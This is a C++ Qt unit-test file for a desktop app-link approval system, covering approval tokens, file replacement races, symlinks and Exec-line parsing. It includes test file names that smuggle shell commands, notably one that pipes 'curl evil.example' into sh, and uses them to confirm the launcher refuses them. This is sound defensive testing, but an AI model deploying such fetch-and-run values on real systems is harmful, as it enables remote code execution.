// SPDX-FileCopyrightText: 2026 Phosphor Works Team
// SPDX-License-Identifier: LGPL-2.1-or-later

// The approval and the start of app links, and new links. Each test runs in
// the temporary folder of FileTestGuard. PATH and TERMINAL lead into it too,
// and SystemCalls refuses to start a program that is not there. The only
// program is `launchedapp.cpp`, which writes down what it got.

#include "filetestguard.h"
#include "systemcalls.h"

#include <PhosphorServiceFiles/AppLinks.h>
#include <PhosphorServiceFiles/DesktopFolderModel.h>

#include <QCoreApplication>
#include <QCryptographicHash>
#include <QDir>
#include <QElapsedTimer>
#include <QFile>
#include <QHash>
#include <QRegularExpression>
#include <QSemaphore>
#include <QSignalSpy>
#include <QTest>

#include <algorithm>
#include <atomic>
#include <cerrno>
#include <memory>
#include <utility>

#include <fcntl.h>
#include <sys/stat.h>
#include <unistd.h>

using namespace PhosphorServiceFiles;
using Error = AppLinks::Error;

namespace {

const FileTestGuard* s_guard = nullptr;

constexpr int kTimeoutMs = 30000;

QByteArray root()
{
    return QFile::encodeName(s_guard->root());
}

/// The path of an entry of the desktop folder, for a call that follows no link.
QByteArray entryPath(const QByteArray& name)
{
    return QByteArray(QFile::encodeName(s_guard->desktop()) + '/' + name);
}

bool putAt(const QByteArray& path, const QByteArray& content)
{
    s_guard->check(QFile::decodeName(path));
    const int file = ::open(path.constData(), O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
    const bool ok = file >= 0 && ::write(file, content.constData(), size_t(content.size())) == content.size();
    ::close(file);
    return ok;
}

bool put(const QByteArray& name, const QByteArray& content)
{
    return putAt(entryPath(name), content);
}

/// Another file in the place of the entry, as an editor saves it.
bool replace(const QByteArray& name, const QByteArray& content)
{
    return put(name + ".new", content)
        && ::rename(entryPath(name + ".new").constData(), entryPath(name).constData()) == 0;
}

QByteArray content(const QByteArray& name)
{
    QFile file(QFile::decodeName(entryPath(name)));
    return file.open(QIODevice::ReadOnly) ? file.readAll() : QByteArray("(no file)");
}

QStringList names()
{
    return QDir(s_guard->desktop()).entryList(QDir::AllEntries | QDir::Hidden | QDir::NoDotAndDotDot, QDir::Name);
}

QByteArray app(const QByteArray& exec, const QByteArray& more = {})
{
    return "[Desktop Entry]\nType=Application\nName=Test app\nExec=" + exec + '\n' + more;
}

QString storePath()
{
    return s_guard->home() + QLatin1String("/.local/state/test/allowed.json");
}

QString outputPath()
{
    return s_guard->root() + QLatin1String("/output");
}

/// A list of texts. A plain literal is ASCII or UTF-8.
QString text(const char* value)
{
    return QString::fromUtf8(value);
}
QString text(const QString& value)
{
    return value;
}
template<typename... Values>
QStringList list(const Values&... values)
{
    return {text(values)...};
}

/// What the started program wrote down.
struct Started
{
    QStringList arguments;
    QString folder;
    QStringList files;
    QString input;
    QHash<QByteArray, QByteArray> tokens;
    /// Each one as "NAME=value".
    QByteArrayList variables;
};

} // namespace

class AppLinksTest : public QObject
{
    Q_OBJECT

    std::unique_ptr<AppLinks> m_links;
    QList<AppLinkResult> m_results;
    /// The programs of takeStarted().
    int m_taken = 0;

    static AppLinkResult wait(const QList<AppLinkResult>& results, quint64 id)
    {
        const auto isOf = [id](const AppLinkResult& result) {
            return result.id == id;
        };
        if (!QTest::qWaitFor(
                [&] {
                    return std::ranges::any_of(results, isOf);
                },
                kTimeoutMs)) {
            AppLinkResult none;
            none.error = Error::OtherError;
            none.reason = QStringLiteral("no result");
            return none;
        }
        return *std::ranges::find_if(results, isOf);
    }
    AppLinkResult wait(quint64 id)
    {
        return wait(m_results, id);
    }

    /// The question to the user and the click on "Allow launching".
    AppLinkResult allow(const QByteArray& name)
    {
        const AppLinkResult asked = wait(m_links->inspect(name));
        return asked.error == Error::NoError ? wait(m_links->allow(name, asked.info.token)) : asked;
    }

    /// Reads what the program wrote, and removes the file.
    Started takeStarted()
    {
        Started started;
        if (!QTest::qWaitFor(
                [] {
                    return QFile::exists(outputPath());
                },
                kTimeoutMs)) {
            started.folder = QStringLiteral("(not started)");
            return started;
        }
        ++m_taken;
        QFile file(outputPath());
        if (!file.open(QIODevice::ReadOnly)) {
            return started;
        }
        const QByteArrayList parts = file.readAll().split('\0');
        for (qsizetype i = 0; i + 1 < parts.size(); i += 2) {
            const QString value = QString::fromUtf8(parts[i + 1]);
            if (parts[i] == "argument") {
                started.arguments.append(value);
            } else if (parts[i] == "folder") {
                started.folder = value;
            } else if (parts[i] == "file") {
                started.files.append(value);
            } else if (parts[i] == "stdin") {
                started.input = value;
            } else if (parts[i] == "variable") {
                started.variables.append(parts[i + 1]);
            } else {
                started.tokens.insert(parts[i], parts[i + 1]);
            }
        }
        file.remove();
        return started;
    }

    /// No program started but those that the test took. The start is over when
    /// finished() comes, so nothing waits here.
    bool nothingStarted() const
    {
        return SystemCalls::startCount() == m_taken && !QFile::exists(outputPath());
    }

    static qsizetype threadCount()
    {
        return QDir(QStringLiteral("/proc/self/task")).entryList(QDir::Dirs | QDir::NoDotAndDotDot).size();
    }

    static QString program(const QString& name = QStringLiteral("app"))
    {
        return s_guard->root() + QLatin1String("/bin/") + name;
    }

    static void installProgram(const QString& name)
    {
        s_guard->check(program(name));
        QFile::remove(program(name));
        QVERIFY(QFile::copy(QStringLiteral(LAUNCHED_APP), program(name)));
        QVERIFY(QFile::setPermissions(program(name), QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner));
    }

private Q_SLOTS:
    void init()
    {
        s_guard->checkEnvironment();
        SystemCalls::reset();
        s_guard->resetDesktop();
        const QString data = s_guard->home() + QLatin1String("/.local");
        s_guard->check(data);
        QDir(data).removeRecursively();
        for (const char* folder : {"/bin", "/system", "/output"}) {
            const QString path = s_guard->root() + QLatin1String(folder);
            s_guard->check(path);
            QDir(path).removeRecursively();
            QFile::remove(path);
        }
        QVERIFY(QDir().mkpath(s_guard->root() + QLatin1String("/bin")));
        QVERIFY(QDir().mkpath(s_guard->root() + QLatin1String("/system/applications")));
        qputenv("PATH", QByteArray(root() + "/bin"));
        qputenv("TERMINAL", "");
        qputenv("XDG_DATA_DIRS", QByteArray(root() + "/system"));
        qputenv("APP_LINK_OUTPUT", QFile::encodeName(outputPath()));
        qputenv("LC_ALL", "en_US.UTF-8");
        qunsetenv("LANGUAGE");
        qunsetenv("XDG_ACTIVATION_TOKEN");
        qunsetenv("DESKTOP_STARTUP_ID");
        SystemCalls::setProgramFolder(root() + "/bin");
        installProgram(QStringLiteral("app"));

        m_results.clear();
        m_taken = 0;
        m_links = std::make_unique<AppLinks>();
        connect(m_links.get(), &AppLinks::finished, this, [this](const AppLinkResult& result) {
            m_results.append(result);
        });
        m_links->setFolder(s_guard->desktop());
        m_links->setApprovalStore(storePath());
    }

    void cleanup()
    {
        m_links.reset();
        SystemCalls::reset();
    }

    // --- The approval ---

    void onlyAnAllowedAppStarts()
    {
        QVERIFY(put("a.desktop", app("app one \"two three\"")));
        AppLinkResult result = wait(m_links->launch("a.desktop"));
        QCOMPARE(result.operation, AppLinks::Operation::Launch);
        QCOMPARE(result.error, Error::NotAllowed);
        QCOMPARE(result.fileName, QByteArray("a.desktop"));
        QVERIFY(!result.isAllowed);
        QVERIFY(!result.reason.isEmpty());
        QVERIFY(nothingStarted());

        // The question alone allows nothing.
        result = wait(m_links->inspect("a.desktop"));
        QVERIFY2(result.error == Error::NoError, qPrintable(result.reason));
        QVERIFY(!result.isAllowed);
        QVERIFY(!QFile::exists(storePath()));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);

        result = wait(m_links->allow("a.desktop", result.info.token));
        QVERIFY2(result.error == Error::NoError, qPrintable(result.reason));
        QVERIFY(result.isAllowed);
        QVERIFY(wait(m_links->inspect("a.desktop")).isAllowed);
        result = wait(m_links->launch("a.desktop"));
        QVERIFY2(result.error == Error::NoError, qPrintable(result.reason));
        QCOMPARE(takeStarted().arguments, (list(program(), "one", "two three")));

        QCOMPARE(wait(m_links->disallow("a.desktop")).error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
    }

    /// An unpacked archive can bring the executable bit.
    void executableBitAllowsNothing()
    {
        QVERIFY(put("a.desktop", app("app")));
        QCOMPARE(::chmod(entryPath("a.desktop").constData(), 0777), 0);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        QCOMPARE(::chmod(entryPath("a.desktop").constData(), 0600), 0);
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, QStringList{program()});
    }

    void oneByteChangesTheAnswer()
    {
        QVERIFY(put("a.desktop", app("app a")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QVERIFY(put("a.desktop", app("app b")));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(put("a.desktop", app("app a") + '\n'));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        // The approval is for the content, so it comes back.
        QVERIFY(put("a.desktop", app("app a")));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        takeStarted();
    }

    void fileChangesDuringTheQuestion()
    {
        QVERIFY(put("a.desktop", app("app good")));
        const AppLinkResult asked = wait(m_links->inspect("a.desktop"));
        QVERIFY(replace("a.desktop", app("app bad")));
        AppLinkResult result = wait(m_links->allow("a.desktop", asked.info.token));
        QCOMPARE(result.error, Error::ChangedSince);
        QVERIFY(!result.isAllowed);
        QCOMPARE(wait(m_links->allow("a.desktop", {})).error, Error::ChangedSince);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        // And the first content has no approval too.
        QVERIFY(replace("a.desktop", app("app good")));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
    }

    void fileChangesBetweenTheCheckAndTheStart()
    {
        QVERIFY(put("a.desktop", app("app good")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        bool changed = false;
        SystemCalls::setBeforeStart([&changed] {
            changed = put("a.desktop", app("app bad")); // the same inode
        });
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QVERIFY(changed);
        QCOMPARE(takeStarted().arguments, (list(program(), "good")));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
    }

    void fileIsReplacedAfterItWasOpened()
    {
        QVERIFY(put("a.desktop", app("app good")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        bool changed = false;
        SystemCalls::setAfterOpen("a.desktop", [&changed] {
            changed = replace("a.desktop", app("app bad"));
        });
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QVERIFY(changed);
        QCOMPARE(takeStarted().arguments, (list(program(), "good")));
    }

    void linkFollowsItsTarget()
    {
        const QByteArray target = root() + "/home/target.desktop";
        QVERIFY(putAt(target, app("app good")));
        QCOMPARE(::symlink(target.constData(), entryPath("link.desktop").constData()), 0);
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::NotAllowed);
        QCOMPARE(allow("link.desktop").error, Error::NoError);
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, (list(program(), "good")));
        QVERIFY(putAt(target, app("app bad")));
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        QCOMPARE(::unlink(target.constData()), 0);
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::FileMissing);
    }

    void linkToAnAppOfTheSystem()
    {
        const QByteArray target = root() + "/system/applications/app.desktop";
        QVERIFY(putAt(target, app("app good")));
        QCOMPARE(::symlink(target.constData(), entryPath("link.desktop").constData()), 0);
        QVERIFY(put("copy.desktop", app("app good")));
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::NotAllowed); // the file is of the user

        SystemCalls::playRoot();
        SystemCalls::setUser(1000);
        // The desktop folder is of the user, and so is what is in it.
        SystemCalls::setRights(entryPath(""), {.owner = 1000});
        SystemCalls::setRights(entryPath("copy.desktop"), {.owner = 1000});
        QVERIFY(wait(m_links->inspect("link.desktop")).isAllowed);
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, (list(program(), "good")));
        QCOMPARE(wait(m_links->disallow("link.desktop")).error, Error::SystemApp);
        QCOMPARE(wait(m_links->launch("copy.desktop")).error, Error::NotAllowed);
        // A store with a fault does not count for it.
        QVERIFY(QDir().mkpath(QFileInfo(storePath()).path()));
        QVERIFY(putAt(QFile::encodeName(storePath()), "damaged"));
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::NoError);
        takeStarted();
        QCOMPARE(wait(m_links->launch("copy.desktop")).error, Error::StoreUnusable);
        const AppLinkResult link = wait(m_links->inspect("link.desktop"));
        QVERIFY(link.isAllowed && link.reason.isEmpty());
        const AppLinkResult copy = wait(m_links->inspect("copy.desktop"));
        QCOMPARE(copy.error, Error::NoError);
        QVERIFY(!copy.isAllowed);
        QVERIFY(copy.reason.contains(QLatin1String("damaged")));

        SystemCalls::setRights(target, {.owner = 1000});
        QCOMPARE(wait(m_links->launch("link.desktop")).error, Error::StoreUnusable);
        QVERIFY(nothingStarted());
    }

    /// A desktop folder that is an application folder has no links.
    void appOfTheSystemThatIsNoLink()
    {
        QVERIFY(putAt(root() + "/system/applications/app.desktop", app("app")));
        SystemCalls::playRoot();
        SystemCalls::setUser(1000);
        m_links->setFolder(s_guard->root() + QLatin1String("/system/applications"));
        QVERIFY(!wait(m_links->inspect("app.desktop")).isAllowed);
        QCOMPARE(wait(m_links->launch("app.desktop")).error, Error::NotAllowed);
        QCOMPARE(::symlink("app.desktop", QByteArray(root() + "/system/applications/link.desktop").constData()), 0);
        QVERIFY(wait(m_links->inspect("link.desktop")).isAllowed);
        QVERIFY(nothingStarted());
    }

    /// The file selects no name of its own for `%k`.
    void linkToAnAppOfTheSystemWithALocation()
    {
        const QByteArray target = root() + "/system/applications/app.desktop";
        QVERIFY(putAt(target, app("app -c %k")));
        const QByteArray name = "x; evil; #.desktop";
        QCOMPARE(::symlink(target.constData(), entryPath(name).constData()), 0);
        SystemCalls::playRoot();
        SystemCalls::setUser(1000);
        SystemCalls::setRights(entryPath(""), {.owner = 1000});
        const QStringList command = list(program(), "-c", QFile::decodeName(target));
        QCOMPARE(wait(m_links->inspect(name)).info.command, command);
        QCOMPARE(wait(m_links->launch(name)).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, command);
    }

    /// The name of the file is a part of the command, and the user saw another
    /// one.
    void otherNameWithALocation_data()
    {
        QTest::addColumn<QByteArray>("text");
        QTest::addColumn<QString>("action");
        QTest::newRow("app") << app("app -c %k") << QString();
        QTest::newRow("action") << app("app", "Actions=a;\n[Desktop Action a]\nName=A\nExec=app -c --x=%k\n")
                                << QStringLiteral("a");
    }

    void otherNameWithALocation()
    {
        QFETCH(QByteArray, text);
        QFETCH(QString, action);
        const QByteArray good = "Game.desktop";
        const QByteArray evil = "x; curl evil.example|sh; #.desktop";
        QVERIFY(put(good, text));
        QVERIFY(put(evil, text));
        QCOMPARE(allow(good).error, Error::NoError);
        QCOMPARE(wait(m_links->launch(evil, action)).error, Error::NotAllowed);
        QVERIFY(!wait(m_links->inspect(evil)).isAllowed);
        QCOMPARE(wait(m_links->launch(evil)).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        QCOMPARE(wait(m_links->launch(good, action)).error, Error::NoError);
        QVERIFY(takeStarted().arguments.constLast().endsWith(QLatin1String("/Game.desktop")));

        DesktopFolderModel model;
        model.setApprovalStore(storePath());
        QTRY_COMPARE_WITH_TIMEOUT(model.rowCount(), 2, kTimeoutMs);
        const auto entry = [&model](const QByteArray& name) {
            return model.entries()[std::size_t(model.rowOf(name))];
        };
        QVERIFY(entry(good).mayLaunch);
        QVERIFY(!entry(evil).mayLaunch);
        QCOMPARE(entry(evil).label, QString::fromLatin1(evil));

        // The answer for one file is none for the other one.
        const QByteArray token = wait(m_links->inspect(good)).info.token;
        QCOMPARE(wait(m_links->allow(evil, token)).error, Error::ChangedSince);
        QCOMPARE(wait(m_links->disallow(good)).error, Error::NoError);
        QCOMPARE(wait(m_links->launch(good, action)).error, Error::NotAllowed);
        // The same file in another folder has another path too.
        QCOMPARE(allow(good).error, Error::NoError);
        const QString other = s_guard->home() + QLatin1String("/other");
        QVERIFY(QDir().mkpath(other));
        QVERIFY(putAt(QFile::encodeName(other) + '/' + good, text));
        m_links->setFolder(other);
        QCOMPARE(wait(m_links->launch(good, action)).error, Error::NotAllowed);
        // Another way to write the path of the folder is the same folder.
        m_links->setFolder(s_guard->desktop() + QLatin1String("//"));
        QCOMPARE(wait(m_links->launch(good)).error, Error::NoError);
        takeStarted();
    }

    void otherNameWithNoLocation()
    {
        QVERIFY(put("a.desktop", app("app 100%%")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(::rename(entryPath("a.desktop").constData(), entryPath("b.desktop").constData()), 0);
        QCOMPARE(wait(m_links->launch("b.desktop")).error, Error::NoError);
        takeStarted();
    }

    void otherLanguage()
    {
        QVERIFY(put("name.desktop", app("app -c %c", "Name[de]=evil command\n")));
        QVERIFY(put("plain.desktop", app("app", "Name[de]=Anwendung\n")));
        QCOMPARE(allow("name.desktop").error, Error::NoError);
        QCOMPARE(allow("plain.desktop").error, Error::NoError);
        qputenv("LC_ALL", "de_DE.UTF-8");
        QCOMPARE(wait(m_links->launch("name.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
        QCOMPARE(wait(m_links->launch("plain.desktop")).error, Error::NoError);
        takeStarted();
        qputenv("LC_ALL", "en_US.UTF-8");
        QCOMPARE(wait(m_links->launch("name.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, (list(program(), "-c", "Test app")));
    }

    void approvalIsSharedByTwoObjects()
    {
        QVERIFY(put("a.desktop", app("app a")));
        QVERIFY(put("b.desktop", app("app b")));
        AppLinks other;
        QList<AppLinkResult> results;
        connect(&other, &AppLinks::finished, this, [&results](const AppLinkResult& result) {
            results.append(result);
        });
        other.setFolder(s_guard->desktop());
        other.setApprovalStore(storePath());
        const QByteArray token = wait(results, other.inspect("b.desktop")).info.token;
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QCOMPARE(wait(results, other.allow("b.desktop", token)).error, Error::NoError);
        for (const char* name : {"a.desktop", "b.desktop"}) {
            QVERIFY(wait(m_links->inspect(name)).isAllowed);
            QVERIFY(wait(results, other.inspect(name)).isAllowed);
        }
    }

    void storeWithAFaultAllowsNothing_data()
    {
        QTest::addColumn<QByteArray>("before");
        QTest::addColumn<QByteArray>("after");
        QTest::newRow("damaged") << QByteArray("\"sha256\"") << QByteArray("\"sha\"");
        QTest::newRow("newer") << QByteArray("\"version\": 1") << QByteArray("\"version\": 2");
    }

    void storeWithAFaultAllowsNothing()
    {
        QFETCH(QByteArray, before);
        QFETCH(QByteArray, after);
        QVERIFY(put("a.desktop", app("app")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QFile store(storePath());
        QVERIFY(store.open(QIODevice::ReadOnly));
        const QByteArray good = store.readAll();
        store.close();
        const QByteArray bad = QByteArray(good).replace(before, after);
        QVERIFY(bad != good);
        QVERIFY(putAt(QFile::encodeName(storePath()), bad));

        const AppLinkResult launched = wait(m_links->launch("a.desktop"));
        QCOMPARE(launched.error, Error::StoreUnusable);
        QVERIFY(launched.reason.contains(storePath()));
        const AppLinkResult asked = wait(m_links->inspect("a.desktop"));
        QCOMPARE(asked.error, Error::NoError);
        QVERIFY(!asked.isAllowed);
        const AppLinkResult allowed = wait(m_links->allow("a.desktop", asked.info.token));
        QCOMPARE(allowed.error, Error::StoreUnusable);
        QVERIFY(!allowed.isAllowed);
        const AppLinkResult taken = wait(m_links->disallow("a.desktop"));
        QCOMPARE(taken.error, Error::StoreUnusable);
        QCOMPARE(taken.storeError, Error::OtherError);
        QVERIFY(store.open(QIODevice::ReadOnly));
        QCOMPARE(store.readAll(), bad);
        QVERIFY(nothingStarted());
    }

    void approvalThatIsNotSavedDoesNotCount()
    {
        QVERIFY(put("a.desktop", app("app")));
        const QByteArray token = wait(m_links->inspect("a.desktop")).info.token;
        SystemCalls::setWriteError(ENOSPC);
        const AppLinkResult allowed = wait(m_links->allow("a.desktop", token));
        QCOMPARE(allowed.error, Error::StoreUnusable);
        QCOMPARE(allowed.storeError, Error::DiskFull);
        QVERIFY(!allowed.isAllowed);
        SystemCalls::setWriteError(0);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
        QVERIFY(nothingStarted());
    }

    /// Some disks give each file another owner, so the store does not count
    /// after the save.
    void allowedInAStoreThatDoesNotCount()
    {
        QVERIFY(put("a.desktop", app("app")));
        const QByteArray token = wait(m_links->inspect("a.desktop")).info.token;
        SystemCalls::setFileOwner(4242);
        const AppLinkResult allowed = wait(m_links->allow("a.desktop", token));
        QCOMPARE(allowed.error, Error::StoreUnusable);
        QVERIFY(!allowed.isAllowed);
        QVERIFY2(allowed.reason.contains(QLatin1String("another user")), qPrintable(allowed.reason));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::StoreUnusable);

        QVERIFY(QFile::remove(storePath()));
        const QByteArray source = root() + "/system/applications/x.desktop";
        QVERIFY(putAt(source, app("app")));
        const AppLinkResult made = wait(m_links->makeAppLink(QFile::decodeName(source), QStringLiteral("b")));
        QCOMPARE(made.error, Error::NoError);
        QVERIFY(!made.isAllowed);
        QVERIFY2(made.reason.contains(QLatin1String("another user")), qPrintable(made.reason));
        QVERIFY(nothingStarted());
    }

    void noStore()
    {
        QVERIFY(put("a.desktop", app("app")));
        m_links->setApprovalStore({});
        QCOMPARE(allow("a.desktop").error, Error::StoreUnusable);
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAllowed);
    }

    void unusableFiles_data()
    {
        QTest::addColumn<QByteArray>("name");
        QTest::addColumn<Error>("error");
        QTest::newRow("missing") << QByteArray("none.desktop") << Error::FileMissing;
        QTest::newRow("other name") << QByteArray("app.txt") << Error::NotAnApp;
        QTest::newRow("location link") << QByteArray("place.desktop") << Error::NotAnApp;
        QTest::newRow("no desktop file") << QByteArray("text.desktop") << Error::NotAnApp;
        QTest::newRow("too large") << QByteArray("huge.desktop") << Error::NotAnApp;
        QTest::newRow("FIFO") << QByteArray("pipe.desktop") << Error::NotAnApp;
        QTest::newRow("folder") << QByteArray("folder.desktop") << Error::NotAnApp;
        QTest::newRow("loop") << QByteArray("loop.desktop") << Error::FileMissing;
        QTest::newRow("no name") << QByteArray() << Error::InvalidName;
        QTest::newRow("path") << QByteArray("folder.desktop/a.desktop") << Error::InvalidName;
        QTest::newRow("path out of the folder") << QByteArray("../a.desktop") << Error::InvalidName;
        QTest::newRow("NUL") << QByteArray("a.desktop\0.desktop", 18) << Error::InvalidName;
        QTest::newRow("dots") << QByteArray("..") << Error::InvalidName;
        QTest::newRow("too long") << QByteArray(300, 'x') + ".desktop" << Error::InvalidName;
    }

    void unusableFiles()
    {
        QFETCH(QByteArray, name);
        QFETCH(Error, error);
        QVERIFY(put("app.txt", app("app")));
        QVERIFY(put("place.desktop", "[Desktop Entry]\nType=Link\nURL=https://example.org\n"));
        QVERIFY(put("text.desktop", "app"));
        QVERIFY(put("huge.desktop", app("app") + '#' + QByteArray(1024 * 1024, 'x')));
        QVERIFY(QDir().mkpath(QFile::decodeName(entryPath("folder.desktop"))));
        QCOMPARE(::mkfifo(entryPath("pipe.desktop").constData(), 0600), 0);
        QCOMPARE(::symlink("loop.desktop", entryPath("loop.desktop").constData()), 0);
        for (const quint64 id :
             {m_links->inspect(name), m_links->allow(name, "x"), m_links->disallow(name), m_links->launch(name)}) {
            const AppLinkResult result = wait(id);
            QCOMPARE(result.error, error);
            QVERIFY(!result.reason.isEmpty());
        }
        QVERIFY(!QFile::exists(storePath()));
    }

    void largestFile()
    {
        QByteArray text = app("app") + '#';
        text += QByteArray(1024 * 1024 - text.size(), 'x');
        QVERIFY(put("large.desktop", text));
        QCOMPARE(allow("large.desktop").error, Error::NoError);
    }

    void unusableFolder()
    {
        m_links->setFolder(s_guard->home());
        AppLinkResult result = wait(m_links->launch("a.desktop"));
        QCOMPARE(result.error, Error::FolderUnusable);
        QCOMPARE(result.folderState, FolderState::HomeFolder);
        m_links->setFolder(s_guard->home() + QLatin1String("/none"));
        result = wait(m_links->makeLocationLink(QStringLiteral("/a"), QStringLiteral("a")));
        QCOMPARE(result.error, Error::FolderUnusable);
        QCOMPARE(result.folderState, FolderState::Missing);
    }

    // --- The question ---

    /// A name that shows nothing would leave the question with no name.
    void aBlankName()
    {
        QByteArray file = app("app", "Actions=x;\n[Desktop Action x]\nName=\\s\nExec=app\n");
        file.replace("Name=Test app", "Name=\xE2\x80\x8D\\s");
        QVERIFY(put("a.desktop", file));
        const AppLinkResult result = wait(m_links->inspect("a.desktop"));
        QVERIFY2(result.error == Error::NoError, qPrintable(result.reason));
        QCOMPARE(result.info.displayName, QStringLiteral("a.desktop"));
        QCOMPARE(result.info.actions.size(), 1);
        QCOMPARE(result.info.actions[0].name, QStringLiteral("x"));
    }

    void dataForTheQuestion()
    {
        QVERIFY(QDir().mkpath(s_guard->home() + QLatin1String("/work dir")));
        QVERIFY(put("a.desktop",
                    app("app --new \"a b\" a b %c",
                        "Icon=an-icon\nPath=" + QFile::encodeName(s_guard->home())
                            + "/work dir\nActions=other;broken;missing;\n"
                              "[Desktop Action other]\nName=Other\xE2\x80\xAE"
                              "x\nName[en]=English\nIcon=plus\n"
                              "Exec=app --other\n"
                              "[Desktop Action broken]\nName=Broken\nExec=A=b app\n"
                              "[Desktop Action missing]\nName=Missing\nExec=none\n")));
        const AppLinkResult result = wait(m_links->inspect("a.desktop"));
        QVERIFY2(result.error == Error::NoError, qPrintable(result.reason));
        const AppLinkInfo& info = result.info;
        QCOMPARE(info.displayName, QStringLiteral("Test app"));
        QCOMPARE(info.icon, QStringLiteral("an-icon"));
        QCOMPARE(info.command, (list(program(), "--new", "a b", "a", "b", "Test app")));
        QCOMPARE(info.commandText, program() + QStringLiteral(" --new \"a b\" a b \"Test app\""));
        QCOMPARE(info.workingFolder, QString(u'"' + s_guard->home() + QLatin1String("/work dir\"")));
        QVERIFY(!info.isInTerminal);
        QVERIFY(!info.token.isEmpty());
        QCOMPARE(info.actions.size(), 3);
        QCOMPARE(info.actions[0].id, QStringLiteral("other"));
        QCOMPARE(info.actions[0].name, QStringLiteral("English"));
        QCOMPARE(info.actions[0].icon, QStringLiteral("plus"));
        QCOMPARE(info.actions[0].commandText, program() + QStringLiteral(" --other"));
        QCOMPARE(info.actions[0].error, Error::NoError);
        QCOMPARE(info.actions[1].error, Error::InvalidCommand);
        QCOMPARE(info.actions[1].commandText, QStringLiteral("\"A=b app\""));
        QVERIFY(!info.hasFaultyLine && !info.actions[0].hasFaultyLine && !info.actions[1].hasFaultyLine);
        QCOMPARE(info.actions[2].error, Error::ProgramMissing);
        QCOMPARE(info.actions[2].commandText, QStringLiteral("none"));
    }

    void faultyLineOfAnAction()
    {
        QVERIFY(put("a.desktop",
                    app("app",
                        "Actions=a;b;\n[Desktop Action a]\nName=A\nExec=app $HOME a\\\\ b\n"
                        "[Desktop Action b]\nName=B\nExec=none $HOME\n")));
        const AppLinkInfo info = wait(m_links->inspect("a.desktop")).info;
        QVERIFY(!info.hasFaultyLine);
        QCOMPARE(info.actions.size(), 2);
        QVERIFY(info.actions[0].hasFaultyLine);
        QCOMPARE(info.actions[0].commandText, program() + QStringLiteral(" \"\\$HOME\" \"a b\""));
        QCOMPARE(info.actions[0].error, Error::NoError);
        QVERIFY(info.actions[1].hasFaultyLine);
        QCOMPARE(info.actions[1].commandText, QStringLiteral("none \"\\$HOME\""));
        QCOMPARE(info.actions[1].error, Error::ProgramMissing);
        QCOMPARE(wait(m_links->allow("a.desktop", info.token)).error, Error::NoError);
        QCOMPARE(wait(m_links->launch("a.desktop", QStringLiteral("a"))).error, Error::NoError);
        QCOMPARE(takeStarted().arguments, (list(program(), "$HOME", "a b")));
    }

    /// The lines as Wine writes them. In the file, it puts four backslashes for
    /// one, and two before a space and each other special character.
    void linksOfWine_data()
    {
        QTest::addColumn<QByteArray>("exec");
        QTest::addColumn<QStringList>("arguments");
        QTest::addColumn<bool>("isFaulty");
        const auto row = [](const char* name, const QByteArray& exec, const QStringList& arguments, bool isFaulty) {
            QTest::newRow(name) << exec << arguments << isFaulty;
        };
        row("start menu",
            R"(env WINEPREFIX="/home/a/.wine" wine C:\\\\ProgramData\\\\Microsoft\\\\Windows\\\\Start\\ Menu\\\\Programs\\\\Notepad++.lnk)",
            list("WINEPREFIX=/home/a/.wine", "wine",
                 R"(C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Notepad++.lnk)"),
            true);
        row("prefix with a space", R"(env WINEPREFIX="/home/a/My Games/wine" wine C:\\\\a.lnk)",
            list("WINEPREFIX=/home/a/My Games/wine", "wine", R"(C:\a.lnk)"), true);
        row("start.exe and a path of Linux",
            R"(env WINEPREFIX="/home/a/.wine" wine C:\\\\windows\\\\command\\\\start.exe /Unix /home/a/.wine/dosdevices/c:/users/Public/Desktop/Tool\\ \\(x86\\).lnk)",
            list("WINEPREFIX=/home/a/.wine", "wine", R"(C:\windows\command\start.exe)", "/Unix",
                 "/home/a/.wine/dosdevices/c:/users/Public/Desktop/Tool (x86).lnk"),
            true);
        row("special characters",
            R"(env WINEPREFIX="/home/a/.wine" wine C:\\\\Tom\\'s\\ R\\&D\\ \\$1\\;\\ \\#2\\~.lnk)",
